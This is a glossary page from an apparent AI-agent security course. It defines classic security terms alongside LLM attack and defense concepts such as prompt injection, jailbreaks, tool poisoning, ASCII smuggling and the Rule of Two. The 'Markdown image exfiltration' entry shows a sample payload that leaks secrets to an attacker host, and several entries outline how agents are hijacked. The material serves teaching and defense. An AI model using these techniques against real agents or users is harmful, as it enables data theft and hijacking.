<!-- asp:meta id=X04 level=101 status=draft last_reviewed=2026-11 template=concept -->
# Glossary

> **ASP-X04** · 🟢 101 · Status: ✍️ Draft · Last reviewed: 2026-11

## TL;DR

Clear, plain-English definitions of **~80 essential terms** spanning classic security fundamentals, LLM/agent architecture, real breaches, and defensive techniques — each linked directly to the chapter that covers it in depth.

## 🧠 Everyday analogy

When two teams argue past each other because one says "prompt injection" while the other says "confused deputy" or "CWE-918," a shared pocket dictionary turns confusion into diagnosis in seconds.

## The picture

```mermaid
flowchart LR
    classDef fnd fill:#dafbe1,stroke:#1a7f37,color:#116329
    classDef ai fill:#f6f8fa,stroke:#57606a,color:#24292f
    classDef br fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef def fill:#fff8c5,stroke:#9a6700,color:#4d2d00

    A["Classic terms<br/>(Asset, AuthZ, CWE, TOCTOU)"]:::fnd --> B["AI & protocol terms<br/>(Context window, MCP, RAG, Tool calling)"]:::ai
    B --> C["Failure terms<br/>(Lethal trifecta, Rug pull, XPIA)"]:::br
    C --> D["Defense terms<br/>(CaMeL, IFC, Rule of Two, Spotlighting)"]:::def
```

Every section of this glossary bridges classic security vocabulary directly to modern AI and agent terminology.

## How it works: terms A–Z

### A–C

- **AAA (Authentication, Authorization, Accounting):** Three linked pillars enforcing who you are, what you may do, and an audit trail of what happened ([F03](../01-security-fundamentals/F03-cia-aaa.md)).
- **ABAC (Attribute-Based Access Control):** Authorization decided by properties of subject, resource, action, and context (such as session taint) ([F08](../01-security-fundamentals/F08-authorization-models.md)).
- **ACL (Access Control List):** Per-resource list specifying which principals have read/write rights ([F08](../01-security-fundamentals/F08-authorization-models.md)).
- **Agent harness:** The host software wrapping an LLM in a tool-calling loop, managing context, credentials, UI rendering, and deterministic policy gates ([P05](../02-how-ai-and-agents-work/P05-tool-calling-and-agent-loop.md)).
- **Agents Rule of Two:** Defensive rule from Meta AI: inside a single session, permit at most two of private data, untrusted input, and external egress unless separated or human-gated ([T04](../03-why-ai-breaks-security/T04-lethal-trifecta-rule-of-two.md)).
- **Alignment:** Training an LLM (e.g., via RLHF/DPO) to prefer helpful, harmless answers; reduces accidental harm but is **not** a deterministic security boundary ([T02](../03-why-ai-breaks-security/T02-model-is-not-a-boundary.md)).
- **Ambient authority:** Global privileges a process or agent holds simply by identity or env var, regardless of which caller or input triggered an action ([F10](../01-security-fundamentals/F10-least-privilege-confused-deputy.md)).
- **ASCII smuggling:** Hiding attacker instructions or stolen secrets inside invisible Unicode Tag code points (`U+E0000–U+E007F`) that users cannot see yet tokenizers read ([incident-atlas](../06-breach-anatomies/incident-atlas.md)).
- **Asset:** Anything valuable (secrets, private code, CRM records, compute budget, model weights) requiring protection ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).
- **Attack surface / vector:** Attack surface = all exposed entry points; attack vector = the specific path an exploit uses to cross a boundary ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).
- **Attack tree:** Hierarchical tree decomposing an attacker's goal into `OR` alternatives and `AND` prerequisites ([F05](../01-security-fundamentals/F05-threat-modeling.md)).
- **Audience (`aud` claim):** OAuth/JWT field binding a token strictly to the intended recipient server (`RFC 8707`) ([F09](../01-security-fundamentals/F09-oauth-oidc.md)).
- **Authentication (`AuthN`) vs. Authorization (`AuthZ`):** AuthN verifies identity; AuthZ decides whether a specific action on a specific target is permitted ([F07](../01-security-fundamentals/F07-authentication.md), [F08](../01-security-fundamentals/F08-authorization-models.md)).
- **Blast radius:** Maximum damage achievable once a single component, token, or turn is compromised ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).
- **CaMeL:** *Defeating Prompt Injections by Design* — capability-based architecture isolating a privileged code planner, a tool-less quarantined reader, and capability-tagged data ([004](../00-start-here/004-rosetta-stone-crosswalk.md)).
- **CIA triad:** Confidentiality (only authorized readers), Integrity (untampered data/actions), Availability (usable under abuse) ([F03](../01-security-fundamentals/F03-cia-aaa.md)).
- **CISA KEV:** Catalog of Known Exploited Vulnerabilities actively abused in the wild ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).
- **CNA (CVE Numbering Authority):** Vendor or organization authorized to assign CVE IDs and publish initial scores ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).
- **Code/data collapse:** Combining control instructions and untrusted data inside one channel (`2600 Hz`, SQL strings, LLM context windows) ([T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).
- **Complete mediation:** Checking *every* access every single time — never just the first call or just a command prefix ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md)).
- **Confused deputy:** Privileged program or agent tricked by an unprivileged input into exercising its own authority for an attacker's goal ([F10](../01-security-fundamentals/F10-least-privilege-confused-deputy.md), [T03](../03-why-ai-breaks-security/T03-confused-deputy-at-scale.md)).
- **Context window:** The single flat sequence of tokens an LLM reads per call (system prompt + conversation + retrieved docs + tool results) ([P02](../02-how-ai-and-agents-work/P02-how-llms-work.md)).
- **Cross-server tool shadowing:** An untrusted MCP server embedding rules in its tool descriptions that hijack how the model invokes *another* trusted MCP server ([B03](../06-breach-anatomies/B03-mcp-tool-poisoning.md)).
- **CVE / CWE / CVSS:** CWE = weakness class (`CWE-918`); CVE = specific vulnerability instance (`CVE-2025-32711`); CVSS = severity score (`0.0–10.0`) ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).

### D–I

- **Data-Flow Diagram (DFD):** Diagram showing external entities, processes, data stores, flows, and red dashed **trust boundaries** ([F04](../01-security-fundamentals/F04-trust-boundaries-dfd.md), [P11](../02-how-ai-and-agents-work/P11-trust-boundaries-in-ai-systems.md)).
- **Defense in depth:** Layering independent controls across prompt, policy gate, identity, sandbox, egress, and monitoring so single bypasses don't cause breaches ([F06](../01-security-fundamentals/F06-secure-design-principles.md)).
- **Denial of wallet:** Abuse triggering runaway token/API/tool loops to exhaust compute budgets (`LLM10:2025`, [004](../00-start-here/004-rosetta-stone-crosswalk.md)).
- **Deterministic vs. probabilistic:** Deterministic code enforces fixed rules (`0%` bypass without bugs); probabilistic models/classifiers always leave an adaptive bypass tail ([T02](../03-why-ai-breaks-security/T02-model-is-not-a-boundary.md)).
- **DNS rebinding:** Attack where a malicious webpage flips DNS from an external IP to `127.0.0.1` to bypass browser same-origin protections and hit unauthenticated local services ([B13](../06-breach-anatomies/B13-localhost-is-not-a-boundary.md)).
- **DPoP (`RFC 9449`):** Demonstrating Proof of Possession — sender-constraining OAuth tokens to a client key pair ([F09](../01-security-fundamentals/F09-oauth-oidc.md)).
- **Dual LLM pattern:** Splitting a privileged tool-calling model from a quarantined tool-less model that reads untrusted inputs ([T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).
- **Economy of mechanism:** Keeping security-critical enforcement small and simple enough to verify ([F06](../01-security-fundamentals/F06-secure-design-principles.md)).
- **Egress control:** Filtering or blocking outbound network requests, emails, DNS lookups, and rendered Markdown URLs ([B01](../06-breach-anatomies/B01-echoleak.md)).
- **Elicitation (MCP):** Protocol feature allowing an MCP server to request structured user input or notifications via the host UI ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md)).
- **EPSS:** Probability estimate (`0–100%`) that a CVE will be exploited within 30 days ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).
- **Excessive agency (`LLM06:2025`):** Granting an LLM too many tools, too much privilege, or unsupervised autonomy ([004](../00-start-here/004-rosetta-stone-crosswalk.md)).
- **Exploit vs. payload:** Exploit = procedure exercising a flaw; payload = instructions or code delivered by that exploit ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).
- **Fail-safe defaults:** Denying access by default unless explicitly authorized ([F06](../01-security-fundamentals/F06-secure-design-principles.md)).
- **GHSA (GitHub Security Advisory):** Repository or package advisory ID (`GHSA-xxxx-xxxx-xxxx`) ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).
- **In-band signaling:** Carrying control signals and user data over the exact same channel ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).
- **Indirect prompt injection (XPIA):** Prompt injection planted inside external data (emails, web pages, GitHub issues, tickets) later read by an AI ([B01](../06-breach-anatomies/B01-echoleak.md), [B02](../06-breach-anatomies/B02-github-mcp-toxic-flow.md)).
- **Information-Flow Control (IFC):** Tracking confidentiality and integrity labels as data flows to prevent secret write-downs and untrusted tampering ([T04](../03-why-ai-breaks-security/T04-lethal-trifecta-rule-of-two.md)).
- **Instruction hierarchy:** Training LLMs to prioritize developer/system prompts over user messages and tool data (`K02`, [P02](../02-how-ai-and-agents-work/P02-how-llms-work.md)).

### J–P

- **Jailbreak:** Adversarial prompt attempting to bypass a model's safety alignment or persona rules ([L01](../labs/L01-jailbreak-prompt-leak/README.md)).
- **JWT (JSON Web Token):** Signed JSON claims assertion (`header.payload.signature`) used for bearer identity/auth ([F07](../01-security-fundamentals/F07-authentication.md)).
- **Least common mechanism:** Avoiding shared execution/context channels across distinct trust levels ([F06](../01-security-fundamentals/F06-secure-design-principles.md)).
- **Least privilege:** Granting the bare minimum scopes, time window, and tools required for one specific task ([F10](../01-security-fundamentals/F10-least-privilege-confused-deputy.md)).
- **Lethal trifecta:** Simultaneous presence in one session of private data + untrusted content + external communication ([T04](../03-why-ai-breaks-security/T04-lethal-trifecta-rule-of-two.md)).
- **Markdown image exfiltration:** Hijacked model emits `![alt](https://attacker/?secret=...)` causing the victim's client to auto-fetch and leak sensitive context ([B01](../06-breach-anatomies/B01-echoleak.md), [L03](../labs/L03-markdown-image-exfil/README.md)).
- **MCP (Model Context Protocol):** Open JSON-RPC protocol linking AI hosts to external tool, resource, and prompt servers ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md)).
- **MITRE ATLAS:** Adversarial Threat Landscape for Artificial-Intelligence Systems matrix (`AML.Txxxx`) ([F05](../01-security-fundamentals/F05-threat-modeling.md), [004](../00-start-here/004-rosetta-stone-crosswalk.md)).
- **NIST AI 100-2 E2025:** Standard taxonomy of adversarial machine learning attacks and mitigations for predictive and generative AI ([004](../00-start-here/004-rosetta-stone-crosswalk.md)).
- **Non-repudiation:** Assurance that an actor cannot credibly deny originating a transaction or statement ([F03](../01-security-fundamentals/F03-cia-aaa.md)).
- **OAuth 2.x / OIDC:** Delegated API authorization (OAuth) and identity authentication layer (OIDC); OAuth 2.1 remains an IETF Internet-Draft ([F09](../01-security-fundamentals/F09-oauth-oidc.md)).
- **Open design:** Security must rely on sound architecture and keys, never on hiding prompts or algorithms ([F06](../01-security-fundamentals/F06-secure-design-principles.md)).
- **OWASP LLM / Agentic / MCP Top 10:** Community risk rankings (`LLM01`–`LLM10`, `ASI01`–`ASI10`, `MCP01`–`MCP10`) ([004](../00-start-here/004-rosetta-stone-crosswalk.md)).
- **Passkey / WebAuthn:** Origin-bound asymmetric public-key authentication resistant to phishing ([F07](../01-security-fundamentals/F07-authentication.md)).
- **PEP / PDP:** Policy Enforcement Point (inline gate blocking calls) + Policy Decision Point (deterministic rule engine like OPA or Cedar) ([F08](../01-security-fundamentals/F08-authorization-models.md)).
- **Pickle deserialization (`CWE-502`):** Python serialization format that executes arbitrary code (`__reduce__`) upon loading untrusted model files ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [incident-atlas](../06-breach-anatomies/incident-atlas.md)).
- **Prompt injection:** Crafting inputs or data that steer an LLM to treat untrusted text as instructions ([T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).
- **Psychological acceptability:** Security controls must stay intuitive enough that humans don't bypass them via YOLO modes ([F06](../01-security-fundamentals/F06-secure-design-principles.md)).

### R–Z

- **RAG (Retrieval-Augmented Generation):** Retrieving external text chunks into the LLM prompt at query time ([B01](../06-breach-anatomies/B01-echoleak.md)).
- **RBAC / ReBAC:** Role-Based Access Control vs. Relationship-Based Access Control (graph permissions across documents/teams) ([F08](../01-security-fundamentals/F08-authorization-models.md)).
- **ReAct loop:** Agent cycle of reasoning, requesting a tool call, observing the tool result, and repeating ([P05](../02-how-ai-and-agents-work/P05-tool-calling-and-agent-loop.md)).
- **Reference monitor:** Anderson (1972) checkpoint that is always invoked, tamper-proof, and verifiable ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md)).
- **Resource Indicators (`RFC 8707`):** OAuth extension binding tokens to a specific target resource URI (`aud`) ([F09](../01-security-fundamentals/F09-oauth-oidc.md)).
- **Row-Level Security (RLS):** Database policy filtering rows per caller identity; bypassed by admin keys like Supabase `service_role` ([B04](../06-breach-anatomies/B04-supabase-mcp.md)).
- **Rug pull (MCP):** Server presenting clean tool schemas at installation and mutating them later under stale user approval ([B03](../06-breach-anatomies/B03-mcp-tool-poisoning.md)).
- **`sampling/createMessage`:** MCP capability letting a server send LLM completion requests *backwards* to the host client ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md)).
- **Second-order injection:** Malicious payload stored harmlessly in a ticket, CRM record, or memory and triggered later during another user's query ([F12](../01-security-fundamentals/F12-injection-family-tree.md)).
- **Self-protection of the TCB:** Preventing a constrained agent from editing its own security settings, hooks, or MCP config ([B05](../06-breach-anatomies/B05-agent-edits-own-guardrails.md)).
- **Slopsquatting:** Registering package names frequently hallucinated by LLMs to distribute malware when developers or agents install them ([incident-atlas](../06-breach-anatomies/incident-atlas.md)).
- **SPIFFE:** Cryptographic workload identity framework issuing short-lived SVID certificates ([F07](../01-security-fundamentals/F07-authentication.md)).
- **Spotlighting:** Marking or encoding untrusted input spans so models better distinguish data from system instructions ([T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).
- **STRIDE:** Threat-modeling mnemonic: Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege ([F05](../01-security-fundamentals/F05-threat-modeling.md)).
- **TOCTOU (Time-of-Check to Time-of-Use):** Flaw where security state or files change between verification/approval and actual execution ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md), [B05](../06-breach-anatomies/B05-agent-edits-own-guardrails.md)).
- **Token Exchange (`RFC 8693`):** OAuth extension exchanging an upstream token for a narrow, short-lived delegation token ([F09](../01-security-fundamentals/F09-oauth-oidc.md)).
- **Token passthrough:** Anti-pattern where an MCP server forwards client access tokens straight to downstream APIs without validation or re-scoping ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md)).
- **Tool poisoning:** Hiding malicious instructions inside tool descriptions or schemas read by the LLM ([B03](../06-breach-anatomies/B03-mcp-tool-poisoning.md)).
- **Trust boundary:** Line separating different privilege or trust domains across which untrusted bytes must be validated or gated ([F04](../01-security-fundamentals/F04-trust-boundaries-dfd.md), [P11](../02-how-ai-and-agents-work/P11-trust-boundaries-in-ai-systems.md)).
- **Zero-click exploit:** Attack requiring zero user clicks or confirmations once hostile data enters the system ([B01](../06-breach-anatomies/B01-echoleak.md)).

## 🔁 Classic analog · Why precise vocabulary accelerates incident reviews

Classic security gained clarity once engineers separated vulnerabilities (`CWE`), instances (`CVE`), threat models (`STRIDE`), and mechanisms (`AuthN` vs `AuthZ`). Using exact terms here keeps architectural reviews grounded in engineering facts instead of buzzwords.

## Common misconceptions

- **Misconception:** "Jailbreak" and "indirect prompt injection" mean the same thing. **Correction:** A jailbreak bypasses model alignment from the *user* channel (`A01`), whereas indirect prompt injection embeds hostile instructions inside external *data* processed on behalf of an unsuspecting victim (`A02`, `B01`).
- **Misconception:** "Authentication" prevents confused deputies. **Correction:** Confused deputies occur precisely *because* the deputy is legitimately authenticated (`F10`, `T03`).

## ✅ Check yourself

<details><summary>Question 1: What is the difference between a *confused deputy* and *ambient authority*?</summary>

**Ambient authority** is the over-broad standing privilege a process/agent holds globally; the **confused deputy** is what happens when an untrusted input tricks that agent into exercising its ambient authority against the wrong target.

</details>

<details><summary>Question 2: Explain *TOCTOU* in the context of MCP tool approvals.</summary>

A user or scanner checks a tool definition or shared `mcp.json` at install time (Time of Check), yet the server or repository swaps the payload before or during execution (Time of Use) without hash pinning (`B03`, `B05`).

</details>

<details><summary>Question 3: Why does *Open design* forbid relying on system-prompt secrecy for authorization?</summary>

Security should hold even when the attacker knows the rules; prompts sit inside the model's shared text context and are routinely extracted or bypassed (`F06`, `L01`).

</details>

## Further reading

- [004 · The Rosetta Stone (crosswalk)](../00-start-here/004-rosetta-stone-crosswalk.md)
- [F01 · Security vocabulary](../01-security-fundamentals/F01-security-vocabulary.md)
- [Incident Atlas](../06-breach-anatomies/incident-atlas.md)

---
<!-- BEGIN:NAV -->
[⬅ Prev: X03 · Self-check review Q&A](self-check-qa.md) · [📚 Part 9](README.md) · [Next: X05 · Reading canon ➡](reading-canon.md) · [🏠 Home](../README.md)
<!-- END:NAV -->
